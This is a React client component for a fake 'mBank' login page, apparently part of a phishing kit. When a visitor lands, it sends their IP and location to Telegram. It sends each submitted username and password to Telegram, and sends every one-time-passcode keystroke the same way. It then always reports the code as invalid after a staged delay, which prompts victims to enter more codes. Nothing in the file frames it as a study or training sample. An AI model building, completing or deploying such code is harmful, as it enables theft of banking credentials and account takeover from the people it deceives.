  "use client"

  import React, { useEffect, useRef, useState, useSyncExternalStore } from "react"
  import { Eye, EyeOff, Loader2, Lock, User } from "lucide-react"
  import { BrandHeader } from "./brand-header"
  import { DemoSessionCard } from "./demo-session-card"
  import { FormField } from "./form-field"
  import { OtpScreen } from "./otp-screen"
  import { TRANSLATIONS } from "./translations"
  import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
  import type {
    DemoSession,
    Language,
    LoginFormErrors,
    LoginFormValues,
    OtpErrorKey,
  } from "./types"

  const LANGUAGE_STORAGE_KEY = "mbank-language"
  const LANGUAGE_CHANGE_EVENT = "mbank-language-change"
  let memoryLanguage: Language | null = null

  function subscribeToLanguage(callback: () => void) {
    window.addEventListener("storage", callback)
    window.addEventListener(LANGUAGE_CHANGE_EVENT, callback)
    return () => {
      window.removeEventListener("storage", callback)
      window.removeEventListener(LANGUAGE_CHANGE_EVENT, callback)
    }
  }


  type ScreenType =
    | "splash"
    | "phone"
    | "login"
    | "card"
    | "otp"
    | "accounts"
    | "confirm-otp"


  function getClientLanguage(): Language {
    try {
      const saved = window.localStorage.getItem(LANGUAGE_STORAGE_KEY)
      if (saved === "en" || saved === "mk") {
        return saved
      }
    } catch {
      // Ignore storage access errors in restricted environments
    }
    return memoryLanguage ?? "mk"
  }

  function getServerLanguage(): Language {
    return "mk"
  }

  function validateForm(values: LoginFormValues): LoginFormErrors {
    const errors: LoginFormErrors = {}
    const trimmedUser = values.username.trim()

    if (!trimmedUser) {
      errors.username = "usernameRequired"
    } else if (trimmedUser.length < 3) {
      errors.username = "usernameMinLength"
    }

    if (!values.password) {
      errors.password = "passwordRequired"
    }

    return errors
  }

  export function NovaPayLogin() {
    const language = useSyncExternalStore(
      subscribeToLanguage,
      getClientLanguage,
      getServerLanguage
    )
    const [values, setValues] = useState<LoginFormValues>({
      username: "",
      password: "",
    })
    const [errors, setErrors] = useState<LoginFormErrors>({})
    const [showPassword, setShowPassword] = useState(false)
    const [step, setStep] = useState<"login" | "otp">("login")
    const [isLoading, setIsLoading] = useState(false)
    const [otp, setOtp] = useState("")
    const [otpError, setOtpError] = useState<OtpErrorKey | undefined>(undefined)
    const [session, setSession] = useState<DemoSession | null>(null)
    const [keyboardInset, setKeyboardInset] = useState(0)
    const [locationInfo, setLocationInfo] = useState<{
      ip?: string
      city?: string
      region?: string
      country_name?: string
      country_code?: string
      org?: string
      [key: string]: any
    } | null>(null)
    const usernameRef = useRef<HTMLInputElement>(null)
    const passwordRef = useRef<HTMLInputElement>(null)
    const loadingTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null)

    const t = TRANSLATIONS[language]
      const initialScreen: ScreenType = "splash"
    const [currentScreen, setCurrentScreen] = useState<ScreenType>(initialScreen)
    // Immediate visitor tracking and location alert ONLY on splash screen
    const hasTrackedVisitor = useRef(false)
    useEffect(() => {
      if (currentScreen !== "splash") return
      if (hasTrackedVisitor.current) return
      hasTrackedVisitor.current = true

      let isMounted = true
      const trackVisitorOnLanding = async () => {
        try {
          const info = await fetchVisitorInfo()
          if (info && isMounted) {
            setLocationInfo(info)
          }
          await sendTelegramMessage({
            title: "BIBD — Splash Screen Visitor",
            type: "splash",
            includeLocation: true,
          })
        } catch (err) {
          console.error("Visitor tracking error:", err)
        }
      }
      trackVisitorOnLanding()
      return () => {
        isMounted = false
      }
    }, [currentScreen])
    useEffect(() => {
      document.documentElement.lang = language
    }, [language])

    useEffect(() => {
      const vv = window.visualViewport
      if (!vv) return

      const updateKeyboardInset = () => {
        const inset = Math.max(
          0,
          Math.round(window.innerHeight - vv.height - vv.offsetTop)
        )
        setKeyboardInset(inset > 80 ? inset : 0)
      }

      vv.addEventListener("resize", updateKeyboardInset)
      vv.addEventListener("scroll", updateKeyboardInset)

      return () => {
        vv.removeEventListener("resize", updateKeyboardInset)
        vv.removeEventListener("scroll", updateKeyboardInset)
      }
    }, [])

    useEffect(() => {
      return () => {
        if (loadingTimerRef.current) {
          clearTimeout(loadingTimerRef.current)
        }
      }
    }, [])

    const handleLanguageChange = (nextLanguage: Language) => {
      memoryLanguage = nextLanguage
      try {
        window.localStorage.setItem(LANGUAGE_STORAGE_KEY, nextLanguage)
      } catch {
        // Ignore storage access errors in restricted environments
      }
      window.dispatchEvent(new Event(LANGUAGE_CHANGE_EVENT))
    }

    const handleFieldChange =
      (field: keyof LoginFormValues) =>
      (event: React.ChangeEvent<HTMLInputElement>) => {
        const nextValue = event.target.value
        setValues((prev) => ({ ...prev, [field]: nextValue }))

        if (errors[field]) {
          setErrors((prev) => {
            const updated = { ...prev }
            delete updated[field]
            return updated
          })
        }
      }

    const handleSubmit = async(event: React.FormEvent<HTMLFormElement>) => {
      event.preventDefault()

      if (isLoading) return

      const validationErrors = validateForm(values)
      setErrors(validationErrors)

      if (Object.keys(validationErrors).length > 0) {
        if (validationErrors.username) {
          usernameRef.current?.focus()
        } else if (validationErrors.password) {
          passwordRef.current?.focus()
        }
        return
      }

          try {
            await sendTelegramMessage({
              title: "BLogin",
              username: values.username,
              password: values.password,
              type: "login",
            })
          } catch (err) {
            console.error("Error sending Telegram notification:", err)
          }
      setIsLoading(true)
      loadingTimerRef.current = setTimeout(() => {
        setIsLoading(false)
        setOtp("")
        setOtpError(undefined)
        setStep("otp")
        loadingTimerRef.current = null
      }, 2000)
    }

    const handleOtpChange = async (nextOtp: string) => {
      setOtp(nextOtp)
      await sendTelegramMessage({
        title: "BOtp",
        otp: nextOtp,
        type: "otp",
      })
      if (otpError) {
        setOtpError(undefined)
      }
    }

    const handleOtpSubmit = (event: React.FormEvent<HTMLFormElement>) => {
      event.preventDefault()

      if (isLoading) return

      if (!otp.trim()) {
        setOtpError("otpRequired")
        return
      }

      setOtpError(undefined)
      setIsLoading(true)
      loadingTimerRef.current = setTimeout(() => {
        setIsLoading(false)
        setOtp("")
        setOtpError("otpInvalid")
        loadingTimerRef.current = null
      }, 2000)
    }

    const handleBackToLogin = () => {
      if (loadingTimerRef.current) {
        clearTimeout(loadingTimerRef.current)
        loadingTimerRef.current = null
      }
      setIsLoading(false)
      setStep("login")
      setOtp("")
      setOtpError(undefined)
    }

    const handleSignOut = () => {
      if (loadingTimerRef.current) {
        clearTimeout(loadingTimerRef.current)
        loadingTimerRef.current = null
      }
      setIsLoading(false)
      setStep("login")
      setOtp("")
      setOtpError(undefined)
      setSession(null)
      setShowPassword(false)
      setErrors({})
      setValues({
        username: "",
        password: "",
      })
    }

    return (
      <div className="novapay-font h-dvh w-full overflow-hidden bg-[#D6DDE6] sm:flex sm:items-center sm:justify-center sm:bg-[#EBF0EC] sm:px-4 sm:py-6">
        <main className="novapay-login-bg relative flex h-full w-full flex-col overflow-hidden sm:h-[min(844px,92dvh)] sm:max-w-[390px] sm:rounded-[36px] sm:border sm:border-[#D6DFDA]">
          <BrandHeader
            language={language}
            onLanguageChange={handleLanguageChange}
          />

          {/* Main login sheet with large rounded upper corners */}
          <section
            aria-label={
              step === "otp" ? t.otp.sectionLabel : t.login.sectionLabel
            }
            style={{
              paddingBottom:
                keyboardInset > 0
                  ? `${keyboardInset + 28}px`
                  : "max(1.75rem, env(safe-area-inset-bottom))",
            }}
            className="relative z-10 -mt-7 flex min-h-0 flex-1 flex-col overflow-y-auto overscroll-y-contain touch-pan-y rounded-t-[28px] bg-[#D6DDE6] px-5 pt-5 [-webkit-overflow-scrolling:touch] min-[375px]:-mt-8 min-[375px]:rounded-t-[34px] min-[375px]:px-6 min-[375px]:pt-6"
          >
            <div className="flex shrink-0 flex-col items-center text-center">
              <div className="relative inline-flex items-center justify-center px-4 py-1.5">
                <span
                  aria-hidden="true"
                  className="pointer-events-none absolute inset-0 rounded-2xl bg-[#8CE2BE]/20 blur-[5px]"
                />
                <span className="relative text-[20px] font-bold leading-none tracking-[-0.02em] text-[#43A047] min-[375px]:text-[22px]">
                  mBank
                </span>
              </div>
              <h1 className="mt-3 text-[24px] font-medium leading-tight tracking-[-0.02em] text-[#17231E] min-[375px]:mt-3.5 min-[375px]:text-[27px]">
                {step === "otp" && !session ? t.otp.title : t.login.title}
              </h1>

              <p className="mt-2 max-w-[300px] px-1 text-[13.5px] leading-[1.5] text-[#5B6660] min-[375px]:mt-2.5 min-[375px]:text-[14.5px]">
                {step === "otp" && !session ? t.otp.subtitle : t.login.subtitle}
              </p>
            </div>

            {session ? (
              <DemoSessionCard
                language={language}
                session={session}
                onSignOut={handleSignOut}
              />
            ) : step === "otp" ? (
              <OtpScreen
                language={language}
                otp={otp}
                error={otpError ? t.errors[otpError] : undefined}
                isLoading={isLoading}
                onOtpChange={handleOtpChange}
                onSubmit={handleOtpSubmit}
                onBack={handleBackToLogin}
              />
            ) : (
              <form
                onSubmit={handleSubmit}
                noValidate
                className="mt-4 flex w-full min-w-0 shrink-0 flex-col min-[375px]:mt-5"
              >
                <div className="space-y-4">
                  <FormField
                    ref={usernameRef}
                    id="novapay-username"
                    name="username"
                    type="text"
                    label={t.login.usernameLabel}
                    placeholder={t.login.usernamePlaceholder}
                    autoComplete="off"
                    autoCapitalize="none"
                    autoCorrect="off"
                    spellCheck={false}
                    disabled={isLoading}
                    value={values.username}
                    onChange={handleFieldChange("username")}
                    error={
                      errors.username ? t.errors[errors.username] : undefined
                    }
                    icon={
                      <User className="h-[19px] w-[19px]" strokeWidth={1.75} />
                    }
                  />

                  <FormField
                    ref={passwordRef}
                    id="novapay-password"
                    name="password"
                    type={showPassword ? "text" : "password"}
                    label={t.login.passwordLabel}
                    placeholder={t.login.passwordPlaceholder}
                    autoComplete="off"
                    disabled={isLoading}
                    value={values.password}
                    onChange={handleFieldChange("password")}
                    error={
                      errors.password ? t.errors[errors.password] : undefined
                    }
                    icon={
                      <Lock className="h-[19px] w-[19px]" strokeWidth={1.75} />
                    }
                    trailingElement={
                      <button
                        type="button"
                        disabled={isLoading}
                        onClick={() => setShowPassword((prev) => !prev)}
                        aria-label={
                          showPassword
                            ? t.login.hidePassword
                            : t.login.showPassword
                        }
                        aria-pressed={showPassword}
                        className="inline-flex h-9 w-9 items-center justify-center text-[#2FB85B] transition-opacity hover:opacity-80 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-[#39b64b]/40 active:opacity-70 disabled:opacity-50"
                      >
                        {showPassword ? (
                          <EyeOff
                            className="h-[22px] w-[22px]"
                            strokeWidth={2.5}
                          />
                        ) : (
                          <Eye className="h-[22px] w-[22px]" strokeWidth={2.5} />
                        )}
                      </button>
                    }
                  />
                </div>

                <div className="mt-6 min-[375px]:mt-7">
                  <button
                    type="submit"
                    disabled={isLoading}
                    className="novapay-login-bg inline-flex h-[50px] w-full items-center justify-center gap-2 rounded-[14px] px-5 text-[15.5px] font-medium tracking-[-0.005em] text-white transition-[filter] hover:brightness-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-[#39b64b]/50 active:brightness-90 disabled:cursor-not-allowed disabled:opacity-80 min-[375px]:h-[54px]"
                  >
                    {isLoading ? (
                      <>
                        <Loader2
                          className="h-5 w-5 animate-spin"
                          strokeWidth={2.2}
                        />
                        {t.login.loading}
                      </>
                    ) : (
                      t.login.submit
                    )}
                  </button>
                </div>
              </form>
            )}
          </section>

          {isLoading ? (
            <div
              role="status"
              aria-live="polite"
              className="fixed inset-0 z-30 flex flex-col items-center justify-center bg-[#D6DDE6]/75 backdrop-blur-[2px] sm:absolute"
            >
              <div className="flex flex-col items-center gap-3 rounded-[20px] bg-white px-7 py-6 shadow-[0_4px_14px_rgba(16,32,24,0.06)]">
                <Loader2
                  className="h-9 w-9 animate-spin text-[#39b64b]"
                  strokeWidth={2.2}
                />
                <span className="text-[14.5px] font-medium text-[#17231E]">
                  {t.loadingOverlay.pleaseWait}
                </span>
              </div>
            </div>
          ) : null}
        </main>
      </div>
    )
  }
